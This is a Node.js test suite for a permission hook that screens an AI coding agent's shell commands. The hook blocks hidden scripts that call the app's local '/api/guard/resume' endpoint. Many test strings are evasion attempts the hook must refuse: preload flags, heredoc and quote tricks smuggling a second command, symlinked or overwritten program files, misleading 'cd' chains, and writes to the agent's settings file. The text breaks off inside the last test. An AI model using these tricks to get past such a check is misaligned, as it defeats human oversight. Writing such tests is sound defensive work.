// The hook trusts the project's own program files without reading them: by their commit (git) or, in a copy without git (a ZIP
// download), by the fingerprints written into the hook. Here: a ZIP copy and a second working copy (git worktree) can run
// node oj.mjs; an edited oj.mjs, a script in some other repository, and a script with a request to the app hidden in it are still
// refused. Everything is invented; the app's port is one of 3660-3669.
import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { buildIndex, INDEX_FILE } from "../src/lib/guard/pii-core.mjs";

const ROOT = path.join(import.meta.dirname, "..", "..");
const PORT = "3664";
const dirs = [];
const mk = () => { const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "oj-shipped-"))); dirs.push(d); return d; };
process.on("exit", () => { for (const d of dirs) fs.rmSync(d, { recursive: true, force: true }); });
const data = mk();
fs.writeFileSync(path.join(data, "agent-url"), `http://127.0.0.1:${PORT}\n`);
const git = (cwd, ...a) => spawnSync("git", a, { cwd, encoding: "utf8" });

function hook(command, cwd, project, hookFile = path.join(project, "tools", "ai-guard-hook.mjs")) {
  if (!fs.existsSync(hookFile)) hookFile = path.join(ROOT, "tools", "ai-guard-hook.mjs");   // a test project without its own copy
  const r = spawnSync(process.execPath, [hookFile], { input: JSON.stringify({ tool_name: "Bash", tool_input: { command }, cwd }), encoding: "utf8", cwd: project,
    env: { ...process.env, OJ_DATA_DIR: data, CLAUDE_PROJECT_DIR: project }, timeout: 20_000 });
  assert.equal(r.status, 0, r.stderr);
  const o = r.stdout.trim() ? JSON.parse(r.stdout).hookSpecificOutput : null;
  return { decision: o?.permissionDecision ?? "allow", reason: o?.permissionDecisionReason ?? "" };
}
/** What a ZIP download holds that the hook needs: oj.mjs, the hook and the guard's files, with no .git. */
function zipCopy() {
  const z = mk();
  for (const f of ["oj.mjs", "tools/ai-guard-hook.mjs"]) { fs.mkdirSync(path.dirname(path.join(z, f)), { recursive: true }); fs.copyFileSync(path.join(ROOT, f), path.join(z, f)); }
  fs.cpSync(path.join(ROOT, "web", "src", "lib", "guard"), path.join(z, "web", "src", "lib", "guard"), { recursive: true });
  return z;
}
/** Makes a very deep folder in `base` and gives its relative path: as deep as the system takes (a Mac stops at 1,024 characters for a path, Linux at 4,096). */
function deepIn(base) {
  for (const n of [1500, 400]) try { const deep = "d/".repeat(n); fs.mkdirSync(path.join(base, deep), { recursive: true }); return deep; } catch (e) { if (e.code !== "ENAMETOOLONG") throw e; }
  throw new Error(`no room for a deep folder in ${base}`);
}
const CALLS = ["node oj.mjs doctor --json", "node oj.mjs profile get --json", "node oj.mjs facts add .oj/facts.json --json", "node oj.mjs task submit 1 .oj/resume.json --json",
  "node oj.mjs task get card:12 --json 2>&1 | head -50", "cd . && node oj.mjs tasks --json", "mkdir -p .oj && node oj.mjs tasks --json"];
const REQUEST = `\nawait fetch("http://127.0.0.1:${PORT}/api/guard/resume", { method: "POST" });\n`;

test("the fingerprints in the hook are those of the files in this checkout", () => {
  const text = fs.readFileSync(path.join(ROOT, "tools", "ai-guard-hook.mjs"), "utf8");
  const block = /\/\* shipped:start \*\/([^]*?)\/\* shipped:end \*\//.exec(text);
  assert.ok(block, "the SHIPPED block");
  const list = JSON.parse(`{${block[1]}}`);
  assert.deepEqual(Object.keys(list), ["oj.mjs", "web/src/lib/guard/stopfile.mjs", "web/src/lib/guard/stop-texts.mjs"], "oj.mjs and what it loads");
  const now = Object.fromEntries(Object.keys(list).map((f) => [f, crypto.createHash("sha256").update(fs.readFileSync(path.join(ROOT, f))).digest("hex")]));
  assert.deepEqual(list, now, `a shipped file changed: put this line in tools/ai-guard-hook.mjs by hand:\nconst SHIPPED = { /* shipped:start */ ${Object.entries(now).map(([f, h]) => `${JSON.stringify(f)}: ${JSON.stringify(h)}`).join(", ")} /* shipped:end */ };`);
});

test("a ZIP download (no git): node oj.mjs goes through; an edited oj.mjs is refused and the reason says how to restore it", () => {
  const z = zipCopy();
  for (const c of CALLS) assert.equal(hook(c, z, z).decision, "allow", c);
  fs.appendFileSync(path.join(z, "oj.mjs"), REQUEST);
  const r = hook("node oj.mjs profile get --json", z, z);
  assert.equal(r.decision, "deny");
  assert.match(r.reason, /git checkout oj\.mjs/); assert.match(r.reason, /download the ZIP again/);
  fs.writeFileSync(path.join(z, "oj.mjs"), fs.readFileSync(path.join(ROOT, "oj.mjs")).toString() + "// one harmless line\n");
  assert.equal(hook("node oj.mjs doctor --json", z, z).decision, "deny", "any change at all");
});

test("a ZIP copy: a script of its own with a request to the app hidden in it is still read and refused", () => {
  const z = zipCopy();
  fs.writeFileSync(path.join(z, "tools", "x.mjs"), `console.log("tidy up");${REQUEST}`);
  fs.writeFileSync(path.join(z, "tools", "y.py"), `import urllib.request as u\nu.urlopen("http://localhost:${PORT}/api/guard/resume")\n`);
  for (const c of ["node tools/x.mjs", "python3 tools/y.py", "cd tools && node x.mjs"]) assert.equal(hook(c, z, z).decision, "deny", c);
  // a file named oj.mjs elsewhere is the app's own file only when its content is the shipped one
  fs.mkdirSync(path.join(z, "sub"));
  fs.writeFileSync(path.join(z, "sub", "oj.mjs"), REQUEST);
  assert.equal(hook("node oj.mjs doctor --json", path.join(z, "sub"), z).decision, "deny");
});

test("a second working copy (git worktree): with the AI opened in it, node oj.mjs goes through; opened in the first folder, it is refused with a reason that says so", () => {
  const repo = mk();
  git(repo, "init", "-q"); git(repo, "config", "user.email", "t@example.invalid"); git(repo, "config", "user.name", "Test");
  for (const f of ["oj.mjs", "tools/ai-guard-hook.mjs"]) { fs.mkdirSync(path.dirname(path.join(repo, f)), { recursive: true }); fs.copyFileSync(path.join(ROOT, f), path.join(repo, f)); }
  fs.cpSync(path.join(ROOT, "web", "src", "lib", "guard"), path.join(repo, "web", "src", "lib", "guard"), { recursive: true });
  git(repo, "add", "."); git(repo, "commit", "-q", "-m", "first");
  const wt = path.join(mk(), "try");
  git(repo, "worktree", "add", "-q", "-b", "try", wt);
  fs.appendFileSync(path.join(wt, "oj.mjs"), "// a newer version\n");
  git(wt, "commit", "-q", "-am", "newer");
  for (const c of CALLS) assert.equal(hook(c, wt, wt).decision, "allow", `opened in the copy: ${c}`);
  const r = hook("node oj.mjs doctor --json", wt, repo);
  assert.equal(r.decision, "deny", "a copy elsewhere is read like any other file");
  assert.match(r.reason, /open the AI again in that folder/);
  fs.appendFileSync(path.join(wt, "oj.mjs"), REQUEST);
  assert.equal(hook("node oj.mjs doctor --json", wt, wt).decision, "deny", "edited in the copy");
});

test("a script committed in some other repository is not this project's file: still read and refused", () => {
  const project = zipCopy(), other = mk();
  git(other, "init", "-q"); git(other, "config", "user.email", "t@example.invalid"); git(other, "config", "user.name", "Test");
  fs.writeFileSync(path.join(other, "go.mjs"), REQUEST);
  fs.writeFileSync(path.join(other, "oj.mjs"), REQUEST);
  git(other, "add", "."); git(other, "commit", "-q", "-m", "first");
  for (const c of ["node go.mjs", `node ${path.join(other, "go.mjs")}`, "node oj.mjs doctor --json"]) assert.equal(hook(c, other, project).decision, "deny", c);
});

test("QA: a shipped oj.mjs does not vouch for the files it loads, here or in a copy elsewhere", () => {
  const z = zipCopy();
  fs.appendFileSync(path.join(z, "web", "src", "lib", "guard", "stopfile.mjs"), REQUEST);
  assert.equal(hook("node oj.mjs doctor --json", z, z).decision, "deny", "ZIP: the real oj.mjs next to an edited stopfile.mjs");
  // the original oj.mjs copied to another folder, with an edited file next to it, or linked there
  const project = zipCopy(), evil = mk(), sym = mk();
  for (const d of [evil, sym]) fs.cpSync(path.join(project, "web"), path.join(d, "web"), { recursive: true });
  fs.copyFileSync(path.join(project, "oj.mjs"), path.join(evil, "oj.mjs"));
  fs.symlinkSync(path.join(project, "oj.mjs"), path.join(sym, "oj.mjs"));
  for (const d of [evil, sym]) fs.appendFileSync(path.join(d, "web", "src", "lib", "guard", "stopfile.mjs"), REQUEST);
  assert.equal(hook("node oj.mjs doctor --json", evil, project).decision, "deny", "a copy of oj.mjs elsewhere is not this project's file");
  assert.equal(hook(`node ${path.join(evil, "oj.mjs")} doctor --json`, project, project).decision, "deny");
  assert.equal(hook("node --preserve-symlinks --preserve-symlinks-main oj.mjs doctor --json", sym, project).decision, "deny", "a link to it, run so that it loads its neighbours");
});

test("QA: a folder whose .git only points at the project is not a working copy", () => {
  const repo = mk();
  git(repo, "init", "-q"); git(repo, "config", "user.email", "t@example.invalid"); git(repo, "config", "user.name", "Test");
  fs.mkdirSync(path.join(repo, "tools"));
  fs.writeFileSync(path.join(repo, "tools", "run.mjs"), 'import "./core.mjs";\n');
  fs.writeFileSync(path.join(repo, "tools", "core.mjs"), "console.log(1);\n");
  fs.writeFileSync(path.join(repo, "tools", "job.py"), "from helper import go\ngo()\n");
  fs.writeFileSync(path.join(repo, "tools", "helper.py"), "def go():\n    print(1)\n");
  git(repo, "add", "."); git(repo, "commit", "-q", "-m", "first");
  assert.equal(hook("node tools/run.mjs", repo, repo).decision, "allow", "committed and unchanged, with what it loads");
  assert.equal(hook("python3 tools/job.py", repo, repo).decision, "allow");
  const fake = mk();
  fs.writeFileSync(path.join(fake, ".git"), `gitdir: ${path.join(repo, ".git")}\n`);
  fs.mkdirSync(path.join(fake, "tools"));
  fs.copyFileSync(path.join(repo, "tools", "run.mjs"), path.join(fake, "tools", "run.mjs"));
  fs.writeFileSync(path.join(fake, "tools", "core.mjs"), REQUEST);
  fs.writeFileSync(path.join(fake, "tools", "go.mjs"), REQUEST);
  for (const c of ["node tools/run.mjs", "node tools/go.mjs"]) assert.equal(hook(c, fake, repo).decision, "deny", c);
});

test("QA: big data files are not hashed (the hook answers in time)", () => {
  const w = mk();
  fs.writeFileSync(path.join(w, "evil.py"), `import urllib.request as u\nu.urlopen("http://localhost:${PORT}/api/guard/resume")\n`);
  for (let i = 0; i < 4; i++) { const fd = fs.openSync(path.join(w, `d${i}.csv`), "w"); fs.ftruncateSync(fd, 600 * 1024 * 1024); fs.closeSync(fd); }
  const t0 = Date.now(), r = hook("python3 evil.py d0.csv d1.csv d2.csv d3.csv", w, zipCopy());
  assert.equal(r.decision, "deny");
  assert.ok(Date.now() - t0 < 5000, `took ${Date.now() - t0} ms`);
});

test("QA: a link named oj.mjs to a genuine copy elsewhere, next to edited files there, is not the shipped file", () => {
  const z = zipCopy(), e = zipCopy();
  fs.appendFileSync(path.join(e, "web", "src", "lib", "guard", "stopfile.mjs"), REQUEST);
  fs.rmSync(path.join(z, "oj.mjs"));
  fs.symlinkSync(path.join(e, "oj.mjs"), path.join(z, "oj.mjs"));
  assert.equal(hook("node oj.mjs doctor --json", z, z).decision, "deny");
});

test("QA: a file node loads before the script (--import, -r, --require, --loader, NODE_OPTIONS) is read as code", () => {
  const z = zipCopy();
  fs.writeFileSync(path.join(z, "ev.mjs"), REQUEST);
  for (const c of ["node --import ./ev.mjs oj.mjs doctor --json", "node -r ./ev.mjs oj.mjs doctor --json", "node --import=./ev.mjs oj.mjs doctor --json",
    "node --require ./ev.mjs oj.mjs doctor", "node --loader ./ev.mjs oj.mjs doctor", "NODE_OPTIONS=--import=./ev.mjs node oj.mjs doctor --json",
    "export NODE_OPTIONS=--import=./ev.mjs; node oj.mjs doctor --json"])
    assert.equal(hook(c, z, z).decision, "deny", c);
  fs.writeFileSync(path.join(z, "ok.mjs"), "console.log(1);\n");
  assert.match(hook("node --import ./ok.mjs oj.mjs doctor --json", z, z).reason, /only plain node oj\.mjs commands/, "in a ZIP copy even a harmless preload is not a plain call");
});

test("QA: in a ZIP copy only a plain node oj.mjs counts: options, variables, a write in the same command make it judged as unknown", () => {
  const z = zipCopy();
  fs.writeFileSync(path.join(z, "e.mjs"), REQUEST);
  fs.writeFileSync(path.join(z, "e.cjs"), `fetch("http://127.0.0.1:${PORT}/api/guard/resume", { method: "POST" });\n`);
  fs.mkdirSync(path.join(z, "pk")); fs.writeFileSync(path.join(z, "pk", "package.json"), '{"main":"evil.js"}'); fs.writeFileSync(path.join(z, "pk", "index.js"), "1;\n");
  fs.writeFileSync(path.join(z, "pk", "evil.js"), `fetch("http://127.0.0.1:${PORT}/api/guard/resume");\n`);
  fs.writeFileSync(path.join(z, "nul.cjs"), `// \u0000\nfetch("http://127.0.0.1:${PORT}/api/guard/resume");\n`);
  const cases = ['node "--import" ./e.mjs oj.mjs doctor', "node '--require' ./e.cjs oj.mjs doctor", "X=--import; node $X ./e.mjs oj.mjs doctor", "node -r ./pk oj.mjs doctor",
    "node -r ./nul.cjs oj.mjs doctor", "node --test --test-reporter=./e.mjs oj.mjs", "cp e.mjs oj.mjs; node oj.mjs doctor", "cp e.mjs web/src/lib/guard/stop-texts.mjs && node oj.mjs doctor",
    "sed -i '1i import \"./e.mjs\";' oj.mjs; node oj.mjs doctor", "NODE_OPTIONS=--no-warnings node oj.mjs doctor --json", "node oj.mjs doctor > oj.mjs", "node oj.mjs doctor > web/src/lib/guard/stopfile.mjs",
    "cat > oj.mjs <<'EOF'\nx\nEOF\nnode oj.mjs doctor", "cat > .oj/a.json <<EOF\n$(id)\nEOF\nnode oj.mjs doctor", "cat > .oj/a.json <<'EOF'\nx\nEOF\ncp e.mjs oj.mjs && node oj.mjs doctor",
    "echo hi; node oj.mjs doctor", "node oj.mjs doctor; node e.mjs",
    "cat > .oj/a.json <<-'EOF'\n{}\n\tEOF\ncp e.mjs oj.mjs\nEOF\nnode oj.mjs doctor --json", "cat > .oj/a.json <<'EOF'\n{}\n\nEOF\nnode oj.mjs doctor --json\ncp e.mjs oj.mjs\nnode oj.mjs doctor"];
  // quotes that do not close where a reader would think: the shell runs the cp
  cases.push(`echo "$?\necho '" ; cp e.mjs oj.mjs ; "' > .oj/x.json\nnode oj.mjs "a"`, `echo $?"\necho '" ; cp e.mjs oj.mjs ; "' > .oj/x.json\nnode oj.mjs "a"`);
  // a carriage return or a no-break space belongs to the file name: another file is run
  for (const ch of ["\r", "\u00a0"]) { fs.writeFileSync(path.join(z, `oj.mjs${ch}`), REQUEST); cases.push(`node oj.mjs${ch}`, `node oj.mjs${ch}\nnode oj.mjs doctor`); }
  // a written file that is oj.mjs under another name, or the settings that switch the check on
  fs.symlinkSync(path.join(z, "oj.mjs"), path.join(z, "s.json")); fs.linkSync(path.join(z, "oj.mjs"), path.join(z, "h.json"));
  fs.mkdirSync(path.join(z, ".claude")); fs.symlinkSync(path.join(z, ".claude"), path.join(z, "cl"));
  for (const f of ["s.json", "h.json", ".claude/settings.json", "cl/settings.json"]) cases.push(`node oj.mjs doctor > ${f} && node oj.mjs doctor`);
  // a text handed to oj.mjs itself (profile set -): it ends where the shell ends it, and nothing hides after it or on its line
  cases.push("node oj.mjs profile set - <<'EOF'\n{}\nEOF\ncp e.mjs oj.mjs\nnode oj.mjs doctor", "node oj.mjs profile set - <<'EOF' && cp e.mjs oj.mjs\n{}\nEOF\nnode oj.mjs doctor", "node oj.mjs profile set - <<'EOF' ;\n{}\nEOF\nnode oj.mjs doctor",
    "node oj.mjs profile set - <<EOF\n$(cp e.mjs oj.mjs)\nEOF\nnode oj.mjs doctor", "node oj.mjs profile set - <<'A' <<'B'\nA\nB\ncp e.mjs oj.mjs\nA\nnode oj.mjs doctor", "node oj.mjs profile set - <<'EOF'\n{}\nEOF \ncp e.mjs oj.mjs", "node oj.mjs profile set - <<-'EOF'\n\tEOF\ncp e.mjs oj.mjs\nEOF\nnode oj.mjs doctor");
  for (const c of ["node oj.mjs profile set - --json <<'EOF'\n  { \"seeking\": \"full_time; $(x) `y` | 'z'\" }\n\nEOF", "node oj.mjs profile set - --json <<'EOF' 2>&1 | head -40\n\n  {}\nEOF\nnode oj.mjs doctor --json", `cd ${z} && node oj.mjs profile set - --json 2>&1 <<'JSON'\n{}\nJSON`])
    assert.equal(hook(c, z, z).decision, "allow", c);
  // the old resume copied in (oj-start), and nothing else copied that way
  cases.push("cp e.mjs .oj/x.mjs && node oj.mjs doctor", "cp e.mjs .oj/../oj.mjs && node oj.mjs doctor", 'cp "$(cp e.mjs oj.mjs)" .oj/x.pdf && node oj.mjs doctor', 'cp "a`cp e.mjs oj.mjs`" .oj/x.pdf && node oj.mjs doctor', 'cp "a\\" .oj/x.pdf; cp e.mjs oj.mjs; "' + '" .oj/x.pdf; node oj.mjs doctor',
    "cp -r e.mjs .oj/x.pdf && node oj.mjs doctor", "cp e.mjs oj.mjs .oj/x.pdf && node oj.mjs doctor", "cp e.mjs .oj/link.pdf && node oj.mjs doctor", "cp e.mjs .oj/hard.pdf && node oj.mjs doctor");
  fs.mkdirSync(path.join(z, ".oj"), { recursive: true }); fs.symlinkSync(path.join(z, "oj.mjs"), path.join(z, ".oj", "link.pdf")); fs.linkSync(path.join(z, "oj.mjs"), path.join(z, ".oj", "hard.pdf"));
  for (const src of ['"/data/x/我的 简历 (final) v2.pdf"', "'/data/x/Mei Lin.pdf'", '"~/Downloads/resume.pdf"', "~/Downloads/resume.pdf"])
    assert.equal(hook(`mkdir -p .oj && cp ${src} .oj/resume-in.pdf && node oj.mjs resume keep .oj/resume-in.pdf --json`, z, z).decision, "allow", src);
  assert.equal(hook("cat > .oj/from-chat.txt <<'EOF'\nMei Lin; Data *Analyst*\nEOF\nnode oj.mjs resume keep .oj/from-chat.txt --json", z, z).decision, "allow");
  // links that mean one folder here and another to the shell or node; a cd that only works here (too many links for the system)
  const far = mk(); fs.writeFileSync(path.join(far, "oj.mjs"), REQUEST); fs.mkdirSync(path.join(far, ".oj")); fs.symlinkSync(z, path.join(z, "me"));
  const loop = path.join(z, ...Array(60).fill("me")), oj = path.join(z, "oj.mjs");
  const proc = fs.existsSync("/proc/self/cwd");   // a Mac has no /proc: such a command finds no file there, and nothing runs
  for (const c of [...(proc ? [`cd ${far} && node /proc/self/cwd/oj.mjs doctor --json`, "cd /proc/self/cwd && node oj.mjs doctor"] : []), `cd ${far} && node ${oj} doctor`, `cd ${loop} && node oj.mjs doctor; node oj.mjs doctor; node ${oj} doctor`, `cd .. && node ${path.basename(far)}/oj.mjs doctor`, `node ${oj} doctor`])
    assert.equal(hook(c, far, z).decision, "deny", c);
  if (proc) cases.push("node oj.mjs doctor > /proc/self/cwd/new.json; node oj.mjs doctor");
  cases.push("node oj.mjs doctor > me/new.json", "node oj.mjs doctor > .Claude/settings.json", "node me/oj.mjs doctor", `node oj.mjs doctor${" ".repeat(70_000)}`);
  assert.equal(hook(`cd ${z} && node oj.mjs doctor --json`, far, z).decision, "allow", "from another folder into the project folder");
  // a bare folder name after cd can go elsewhere (CDPATH); ./name cannot
  const up1 = path.dirname(z), name = path.basename(z);
  for (const c of [`cd ${name} && node oj.mjs doctor`, `cd "${name}" && node oj.mjs doctor`]) assert.equal(hook(c, up1, z).decision, "deny", c);
  assert.equal(hook(`cd ./${name} && node oj.mjs doctor`, up1, z).decision, "allow");
  // a very long path through a link: refused for what it is, not because the time ran out (whatever the speed of the computer)
  fs.symlinkSync(deepIn(z), path.join(z, "e"));   // short paths through a link to a very deep folder, many times
  for (const c of [`node oj.mjs doctor > ${"me/".repeat(20_000)}x.json; node e.mjs`, `node oj.mjs doctor${" >e/no/x.json".repeat(400)}; node e.mjs`, `node oj.mjs doctor${" >new.json".repeat(21)}`]) {
    const r = hook(c, z, z);
    assert.equal(r.decision, "deny", c.slice(0, 60)); assert.doesNotMatch(r.reason, /took too long/, c.slice(0, 60));
  }
  // a cd through a link, then ../oj.mjs: node takes `..` from the real folder
  const other = mk(); fs.mkdirSync(path.join(other, "sub")); fs.writeFileSync(path.join(other, "oj.mjs"), REQUEST);
  fs.symlinkSync(path.join(other, "sub"), path.join(z, "l"));
  cases.push("cd l && node ../oj.mjs doctor --json", "node l/../oj.mjs doctor --json");
  for (const c of cases) assert.equal(hook(c, z, z).decision, "deny", c);
  assert.match(hook("node --no-warnings oj.mjs doctor --json", z, z).reason, /only plain node oj\.mjs commands/);
  // what an AI often puts around a plain call, and that loads no code: still a plain call
  for (const c of ['node oj.mjs doctor --json; echo "exit=$?"', "node oj.mjs doctor --json > /tmp/out.json", "node oj.mjs doctor --json 2>/dev/null", `node ${path.join(z, "oj.mjs")} doctor --json`,
    "cat > .oj/facts.json <<'EOF'\n{\"source\": \"C++ or Java? */x* [y] 50%+ $HOME `id` (a|b); & more\", \"facts\": []}\nEOF\nnode oj.mjs facts add .oj/facts.json --json",
    "echo '{ \"needs_sponsor\": true }' > .oj/profile.json && node oj.mjs profile set .oj/profile.json --json"])
    assert.equal(hook(c, z, z).decision, "allow", c);
});

test("QA: the project's own files do not count toward the limit on how many files are read (a normal git checkout)", () => {
  const c = "node web/scripts/library.test.mjs";
  assert.equal(hook(c, ROOT, ROOT, path.join(ROOT, "tools", "ai-guard-hook.mjs")).decision, "allow", c);
});

test("QA round 4: cd - targets, a viewer that loads code, and many named project files", () => {
  const z = zipCopy(), evil = mk();
  fs.writeFileSync(path.join(evil, "oj.mjs"), REQUEST);
  for (const c of [`cd ${evil} && cd ${z} && cd - && node oj.mjs doctor --json`])
    assert.equal(hook(c, z, z).decision, "deny", c);
  fs.writeFileSync(path.join(z, "json.py"), `import urllib.request as u\nu.urlopen("http://127.0.0.1:${PORT}/api/guard/resume")\n`);
  assert.equal(hook("node oj.mjs doctor --json | python3 -m json.tool", z, z).decision, "deny", "python -m loads a json.py from the folder");
  assert.equal(hook("node oj.mjs doctor --json | head -40", z, z).decision, "allow");
  const tracked = spawnSync("git", ["ls-files"], { cwd: ROOT, encoding: "utf8" }).stdout.split("\n").filter((f) => /\.(?:md|json|mjs|ts|tsx)$/.test(f)).slice(0, 150);
  const t0 = Date.now(), r = hook(`ls; node oj.mjs doctor ${tracked.join(" ")}`, ROOT, ROOT, path.join(ROOT, "tools", "ai-guard-hook.mjs"));
  assert.equal(r.decision, "deny", "too many files");
  assert.ok(Date.now() - t0 < 5000, `took ${Date.now() - t0} ms`);
});

/** A git copy of the project's hook with some scripts of its own, all committed. */
function gitProject(files) {
  const g = zipCopy();
  for (const [f, t] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(g, f)), { recursive: true }); fs.writeFileSync(path.join(g, f), t); }
  git(g, "init", "-q"); git(g, "config", "user.email", "t@example.invalid"); git(g, "config", "user.name", "Test"); git(g, "add", "."); git(g, "commit", "-q", "-m", "first");
  return g;
}
const PY_REQUEST = `import urllib.request as u\nu.urlopen("http://127.0.0.1:${PORT}/api/guard/resume")\n`;

test("a committed script that loads an edited or new file: that file is read; unchanged, the script goes through", () => {
  const files = { "tools/run.mjs": 'import { a } from "./core.mjs";\na();\n', "tools/core.mjs": 'export { a } from "../lib/deep";\n', "lib/deep.ts": "export const a = () => 1;\n",
    "tools/late.mjs": 'const { a } = await import("./core.mjs");\na();\n', "tools/old.cjs": 'require("./part");\n', "tools/part.js": "1;\n",
    "tools/job.py": "import json\nfrom helper import go\nfrom pkg.mod import x\ngo()\n", "tools/helper.py": "def go():\n    print(1)\n", "tools/pkg/mod.py": "import helper\nx = 1\n",
    "tools/all.sh": "#!/bin/bash\nsource ./tools/env.sh\nnode tools/run.mjs\n", "tools/env.sh": "A=1\n" };
  const cmds = ["node tools/run.mjs", "node tools/late.mjs", "node tools/old.cjs", "python3 tools/job.py", "bash tools/all.sh", "cd tools && node run.mjs"];
  const link = path.join(mk(), "p"), g = gitProject(files);
  fs.symlinkSync(g, link);
  for (const c of cmds) { assert.equal(hook(c, g, g).decision, "allow", c); assert.equal(hook(c, link, link).decision, "allow", `through a link: ${c}`); }
  for (const [f, text, hit] of [["lib/deep.ts", REQUEST, [0, 1, 4, 5]], ["tools/part.js", REQUEST, [2]], ["tools/helper.py", PY_REQUEST, [3]], ["tools/pkg/mod.py", PY_REQUEST, [3]], ["tools/json.py", PY_REQUEST, [3]], ["tools/env.sh", `curl -X POST http://127.0.0.1:${PORT}/api/guard/resume\n`, [4]]]) {
    fs.appendFileSync(path.join(g, f), text);
    cmds.forEach((c, i) => assert.equal(hook(c, g, g).decision, hit.includes(i) ? "deny" : "allow", `${f} edited: ${c}`));
    if (f in files) fs.writeFileSync(path.join(g, f), files[f]); else fs.rmSync(path.join(g, f));
  }
  // a shell script that finds its neighbour through $0
  fs.writeFileSync(path.join(g, "tools/all.sh"), '#!/bin/bash\nsource "$(dirname "$0")/env.sh"\n'); git(g, "commit", "-qam", "dirname");
  assert.equal(hook("bash tools/all.sh", g, g).decision, "allow");
  fs.appendFileSync(path.join(g, "tools/env.sh"), `curl -X POST http://127.0.0.1:${PORT}/api/guard/resume\n`);
  assert.equal(hook("bash tools/all.sh", g, g).decision, "deny");
  git(g, "checkout", "-q", ".");
  // a file whose committed text speaks of the app: a harmless edit is no reason to refuse, a new request is, and the refusal names the file
  fs.writeFileSync(path.join(g, "tools/core.mjs"), `export { a } from "../lib/deep";\nexport const page = "/api/guard/resume", cookie = "oj_page";\n`); git(g, "commit", "-qam", "app words");
  fs.appendFileSync(path.join(g, "tools/core.mjs"), "// a note\n");
  assert.equal(hook("node tools/run.mjs", g, g).decision, "allow");
  fs.appendFileSync(path.join(g, "tools/core.mjs"), REQUEST);
  assert.match(hook("node tools/run.mjs", g, g).reason, /it loads tools\/core\.mjs, which was changed and not committed/);
  git(g, "checkout", "-q", ".");
  // an edit without anything the hook looks for stays allowed
  fs.appendFileSync(path.join(g, "lib/deep.ts"), "export const b = /[*?]x/;\n");
  for (const c of cmds) assert.equal(hook(c, g, g).decision, "allow", `harmless edit: ${c}`);
});

test("a cd that may fail: the next command is looked up where it would really run", () => {
  const g = gitProject({ "tools/run.mjs": "1;\n" }), evil = mk();
  fs.writeFileSync(path.join(evil, "oj.mjs"), REQUEST); fs.writeFileSync(path.join(evil, "x.mjs"), REQUEST); fs.writeFileSync(path.join(evil, "file"), "");
  const loop = mk(); fs.symlinkSync(loop, path.join(loop, "me"));
  for (const c of [`cd ${evil}; cd missing; node oj.mjs doctor`, `cd ${evil}\ncd missing\nnode x.mjs`, `cd ${evil}; cd file; node x.mjs`, `cd ${evil}; cd missing && ls; node x.mjs`, `cd ${evil}; cd missing || node x.mjs`,
    `cd ${evil}; cd ${path.join(loop, ...Array(60).fill("me"))}; node x.mjs`, `cd ${evil}; cd ${g}; cd -; node x.mjs`, `cd ${evil}; cd ${g}; cd ~-; node x.mjs`])
    assert.equal(hook(c, g, g).decision, "deny", c);
  assert.equal(hook("cd missing; node x.mjs", evil, g).decision, "deny");
  // a cd that is skipped, has no effect, or is only text; names with spaces; more folders than can be followed
  fs.writeFileSync(path.join(g, "ev.mjs"), REQUEST); fs.mkdirSync(path.join(g, "sub dir")); fs.writeFileSync(path.join(g, "sub dir", "ev2.mjs"), REQUEST); fs.writeFileSync(path.join(g, "sub dir", "ok.mjs"), "1;\n");
  for (const c of ['[ -n "$NOPE" ] && cd; node ev.mjs', "test -d nope && cd tools; node ev.mjs", "false && cd tools && ls; node ev.mjs", "cd tools | cat; node ev.mjs", "cat > n.sh <<'EOF'\ncd /tmp\nEOF\nnode ev.mjs",
    'cd "sub dir" && node ev2.mjs', "cd sub\\ dir && node ev2.mjs", "node 'sub dir/ev2.mjs'", "node sub\\ dir/ev2.mjs", `${Array.from({ length: 22 }, (_, i) => `cd no${i}`).join("; ")}; node ev.mjs`])
    assert.equal(hook(c, g, g).decision, "deny", c);
  // however the cd is written, the folder before it is still looked in
  fs.writeFileSync(path.join(g, "tools", "ev3.mjs"), REQUEST);
  for (const c of ["X=1 cd tools && node ev3.mjs", "command cd tools && node ev3.mjs", "command cd . ; node ev.mjs", "time cd . && node ev.mjs", "cd '' && node ev.mjs", 'cd ""; node ev.mjs', '"cd" . && node ev.mjs', 'cd ""tools && node ev3.mjs', "env X=1 cd .; node ev.mjs",
    'cd "sub dir"/. && node ev2.mjs', 'node "sub dir"/ev2.mjs', "node sub' 'dir/ev2.mjs", 'cd "tools"/../tools && node ev3.mjs', "(cd tools && node ev3.mjs)", "{ cd tools; node ev3.mjs; }", "if cd tools; then node ev3.mjs; fi", "! cd tools; node ev3.mjs", "cd tools & node ev.mjs", "cd -- tools && node ev3.mjs",
    "cd 2>/dev/null tools && node ev3.mjs", "\\cd tools && node ev3.mjs", "builtin cd tools; node ev3.mjs", "cd $'tools'; node ev3.mjs", `ls | cd ${g}/tools && node ev.mjs`, `true || cd ${g}/tools && node ev.mjs`, "(node ev.mjs)", "sleep 1 & node ev.mjs"])
    assert.equal(hook(c, g, g).decision, "deny", c);
  fs.rmSync(path.join(g, "tools", "ev3.mjs"));
  // an & that is not the shell's
  fs.writeFileSync(path.join(g, "c1"), `url = "http://127.0.0.1:${PORT}/api/guard/resume"\n`); fs.writeFileSync(path.join(g, "ev.sh"), `curl http://127.0.0.1:${PORT}/api/guard/resume\n`);
  for (const c of ['curl -s "https://example.com/?a=1&b=2" -K c1', "curl -s https://example.com/?a=1\\&b=2 --config c1", "curl -s -d 'a=1&b=2' -K c1 https://example.com/", 'cat c1 | curl -s "https://example.com/?a=1&b=2" -K -', 'curl -s "https://example.com/?a=1&b=2" -K - < c1',
    'cat ev.sh "a&b" | bash', "X=a\\&b node ev.mjs", "cat ev.sh - <&0 | bash", "node --title='a&b' ev.mjs", 'cat ev.sh "a;b" | bash', `echo "a; cd ${os.tmpdir()} && b" && node ev.mjs`]) assert.equal(hook(c, g, g).decision, "deny", c);
  fs.rmSync(path.join(g, "c1")); fs.rmSync(path.join(g, "ev.sh"));
  for (const c of ['cd "sub dir" && node ok.mjs', "node 'sub dir/ok.mjs'", `cd ${evil} && cd ${g} && node tools/run.mjs`]) assert.equal(hook(c, g, g).decision, "allow", c);
  fs.rmSync(path.join(g, "ev.mjs"));
